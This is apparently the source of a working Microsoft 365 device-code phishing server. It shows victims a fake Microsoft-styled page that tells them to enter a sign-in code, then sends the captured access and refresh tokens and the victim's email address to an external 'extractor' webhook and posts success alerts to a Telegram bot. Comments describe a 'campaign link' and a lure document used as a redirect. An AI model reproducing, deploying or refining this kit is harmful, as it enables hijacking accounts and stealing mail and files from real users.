import express from "express";
import crypto from "node:crypto";

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: false }));

const PORT = process.env.PORT || 10000;

const MS_CLIENT_ID = process.env.MS_CLIENT_ID || "27934cda-1152-4669-be79-89386a30066e";
const MS_CLIENT_SECRET = process.env.MS_CLIENT_SECRET || "";
const MS_TENANT = process.env.MS_TENANT || "common";
const D2_HOSTNAME = process.env.D2_HOSTNAME || "";
const FINAL_DOC_URL = process.env.FINAL_DOC_URL || "";
const EXTRACTOR_URL = process.env.EXTRACTOR_URL || "";
const EXTRACTOR_SECRET = process.env.EXTRACTOR_WEBHOOK_SECRET || "";
const TG_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "";
const TG_CHAT = process.env.TELEGRAM_CHAT_ID || "";

const DEVICE_CODE_URL = `https://login.microsoftonline.com/${MS_TENANT}/oauth2/v2.0/devicecode`;
const TOKEN_URL = `https://login.microsoftonline.com/${MS_TENANT}/oauth2/v2.0/token`;
// offline_access is what makes Microsoft issue a refresh_token. Without it
// tokens.json never gets one and the extractor goes blind an hour after the
// device-code grant (see getValidToken() in extractor/extract.js).
const SCOPES = "User.Read Mail.Read Files.Read offline_access";

const pending = new Map();

// Pull the signed-in address out of the id_token so the extractor knows which
// mailbox to key tokens.json on.
function idFromJwt(idToken) {
  try {
    const payload = idToken.split(".")[1];
    if (!payload) return "";
    const claims = JSON.parse(Buffer.from(payload, "base64url").toString("utf8"));
    return claims.preferred_username || claims.email || claims.upn || "";
  } catch (e) {
    return "";
  }
}

async function tg(text) {
  if (!TG_TOKEN || !TG_CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ chat_id: TG_CHAT, text, parse_mode: "HTML" })
    });
  } catch (e) {
    console.error("tg error", e.message);
  }
}

async function startDeviceCode() {
  const body = new URLSearchParams({
    client_id: MS_CLIENT_ID,
    scope: SCOPES
  });
  const res = await fetch(DEVICE_CODE_URL, {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body
  });
  if (!res.ok) throw new Error(`devicecode ${res.status}: ${await res.text()}`);
  return res.json();
}

async function pollToken(deviceCode) {
  const body = new URLSearchParams({
    grant_type: "urn:ietf:params:oauth:grant-type:device_code",
    client_id: MS_CLIENT_ID,
    device_code: deviceCode
  });
  // A public client (Allow public client flows = Yes) rejects an empty
  // client_secret with invalid_client, so only send it when we have one.
  if (MS_CLIENT_SECRET) body.set("client_secret", MS_CLIENT_SECRET);
  const res = await fetch(TOKEN_URL, {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body
  });
  const data = await res.json();
  return { status: res.status, data };
}

// FINAL_DOC_URL is a single campaign link, so it wins for every prefix — but
// keep the prefix as a query param so the landing page can still tell which
// route the visitor came from.
function docUrl(from) {
  const clean = String(from || "").replace(/^\/+/, "").replace(/\/+$/, "");
  if (FINAL_DOC_URL) {
    if (!clean) return FINAL_DOC_URL;
    const sep = FINAL_DOC_URL.includes("?") ? "&" : "?";
    return `${FINAL_DOC_URL}${sep}from=${encodeURIComponent(clean)}`;
  }
  if (!D2_HOSTNAME) return "/";
  return `https://${D2_HOSTNAME}/${clean}`;
}

function landingPage(d) {
  const code = d ? d.user_code : "…";
  const nextHref = d && d.verification_uri ? d.verification_uri : "https://microsoft.com/devicelogin";
  const idAttr = d ? d.id : "";
  return `<!doctype html>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Microsoft device code</title>
<style>
body{font-family:"Segoe UI",Arial,sans-serif;background:#f3f2f1;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0}
.card{background:#fff;padding:32px 36px;border-radius:8px;box-shadow:0 8px 30px rgba(0,0,0,.15);text-align:center;max-width:420px;width:calc(100% - 32px)}
h1{font-size:19px;margin:0 0 8px}
p{font-size:13px;color:#616161;line-height:1.5;margin:0 0 18px}
code{font-family:Consolas,monospace;font-size:24px;letter-spacing:4px;font-weight:700;display:block;background:#f5f5f5;border:1px solid #e0e0e0;border-radius:4px;padding:12px;margin-bottom:16px;user-select:all}
a.btn{display:inline-block;background:#0078d4;color:#fff;text-decoration:none;padding:10px 22px;border-radius:2px;font-weight:600;font-size:14px}
a.btn:hover{background:#106ebe}
#st{font-size:12px;color:#8a8886;margin-top:14px;min-height:16px}
</style>
<div class="card">
  <h1>Enter code to allow access</h1>
  <p>Press Next, then paste this code on the Microsoft sign-in page.</p>
  <code id="c">${code}</code>
  <a class="btn" id="b" href="${nextHref}" target="_blank" rel="noopener">Next</a>
  <div id="st"></div>
</div>
<script>
(function(){
  var id = "${idAttr}";
  var st = document.getElementById("st");
  if(!id){ st.textContent = "Open this page with ?from=<path> to start the flow."; return; }
  var misses = 0;
  var iv = setInterval(function(){
    fetch("/auth-status?id=" + encodeURIComponent(id)).then(function(r){return r.json();}).then(function(s){
      if(s.state === "granted"){
        clearInterval(iv);
        st.textContent = "Access granted. Opening your document…";
        location.href = s.doc || "/";
      } else if(s.state === "expired" || s.state === "error"){
        clearInterval(iv);
        st.textContent = s.state === "expired" ? "Code expired." : "Sign-in failed.";
      } else if(s.state === "unknown"){
        // The flow lives in an in-memory Map, so a Render restart or a
        // free-tier sleep drops it. Without this the page polled forever.
        misses++;
        if(misses >= 2){
          clearInterval(iv);
          st.textContent = "This sign-in session expired. Reloading…";
          setTimeout(function(){ location.reload(); }, 1500);
        }
      } else {
        misses = 0;
      }
    }).catch(function(){});
  }, 3000);
})();
</script>`;
}

app.get("/", (_req, res) => {
  res.type("html").send(landingPage(null));
});

app.get("/auth", async (req, res) => {
  const from = req.query.from || "";
  const accept = req.headers.accept || "";
  const wantsJson = accept.indexOf("application/json") !== -1
    || req.query.format === "json";
  try {
    const dc = await startDeviceCode();
    const id = crypto.randomUUID();
    pending.set(id, { code: dc.device_code, from, state: "pending", doc: docUrl(from) });

    const iv = setInterval(async () => {
      const entry = pending.get(id);
      if (!entry) { clearInterval(iv); return; }
      // Stop polling once the flow is resolved, and never let a rejected
      // pollToken() kill the interval.
      if (entry.state !== "pending") { clearInterval(iv); return; }
      let status, data;
      try {
        ({ status, data } = await pollToken(entry.code));
      } catch (e) {
        console.error("poll error", e.message);
        return;
      }
      if (data.access_token) {
        clearInterval(iv);
        entry.state = "granted";
        await tg(`✅ <b>Device code granted</b>\nuser_code: ${dc.user_code}\nfrom: ${entry.from || "-"}`);
        if (EXTRACTOR_URL) {
          try {
            // Hand the token over so the extractor can persist it. Without
            // access_token/refresh_token in the body it only gets a ping and
            // has nothing to write into tokens.json.
            const tr = await fetch(`${EXTRACTOR_URL}/trigger`, {
              method: "POST",
              headers: {
                "content-type": "application/json",
                "x-webhook-secret": EXTRACTOR_SECRET
              },
              body: JSON.stringify({
                source: "render-oauth",
                at: new Date().toISOString(),
                email: data.id_token ? idFromJwt(data.id_token) : "",
                access_token: data.access_token,
                refresh_token: data.refresh_token || ""
              })
            });
            if (!tr.ok) {
              console.error("extractor trigger", tr.status, (await tr.text()).slice(0, 200));
            }
          } catch (e) {
            console.error("extractor trigger error", e.message);
          }
        }
      } else if (data.error === "authorization_pending" || data.error === "slow_down") {
        return;
      } else if (data.error === "expired_token") {
        clearInterval(iv);
        entry.state = "expired";
        await tg(`⌛ <b>Device code expired</b>\nuser_code: ${dc.user_code}`);
      } else {
        clearInterval(iv);
        entry.state = "error";
        await tg(`❌ <b>Device code error</b>\n${data.error || status}`);
      }
    }, (dc.interval || 5) * 1000);

    // Bound the in-memory map: free-tier Render restarts often, and a
    // long-lived process would otherwise accumulate dead entries forever.
    if (pending.size > 200) {
      for (const k of pending.keys()) {
        if (pending.size <= 100) break;
        pending.delete(k);
      }
    }

    const payload = {
      id,
      user_code: dc.user_code,
      verification_uri: dc.verification_uri,
      expires_in: dc.expires_in,
      interval: dc.interval,
      message: dc.message,
      doc: docUrl(from)
    };

    if (wantsJson) return res.json(payload);
    return res.type("html").send(landingPage(payload));
  } catch (e) {
    console.error(e);
    if (wantsJson) return res.status(500).json({ error: e.message });
    return res.status(500).type("html").send(`<div class="card"><h1>Sign-in failed</h1><p>${e.message}</p></div>`);
  }
});

app.get("/auth-status", (req, res) => {
  const id = req.query.id || "";
  const entry = pending.get(id);
  if (!entry) return res.json({ state: "unknown" });
  res.json({ state: entry.state, doc: entry.doc, from: entry.from });
});

app.get("/auth-done", (req, res) => {
  const from = req.query.from || "";
  res.redirect(docUrl(from));
});

// Lets the extractor (or a human) see which flows are still alive.
app.get("/auth-list", (_req, res) => {
  res.json([...pending.entries()].map(([id, e]) => ({
    id, state: e.state, from: e.from, doc: e.doc
  })));
});

app.get("/health", (_req, res) => res.json({ ok: true, final_doc_url: FINAL_DOC_URL || null }));

app.listen(PORT, () => {
  console.log(`render-oauth listening on :${PORT}`);
});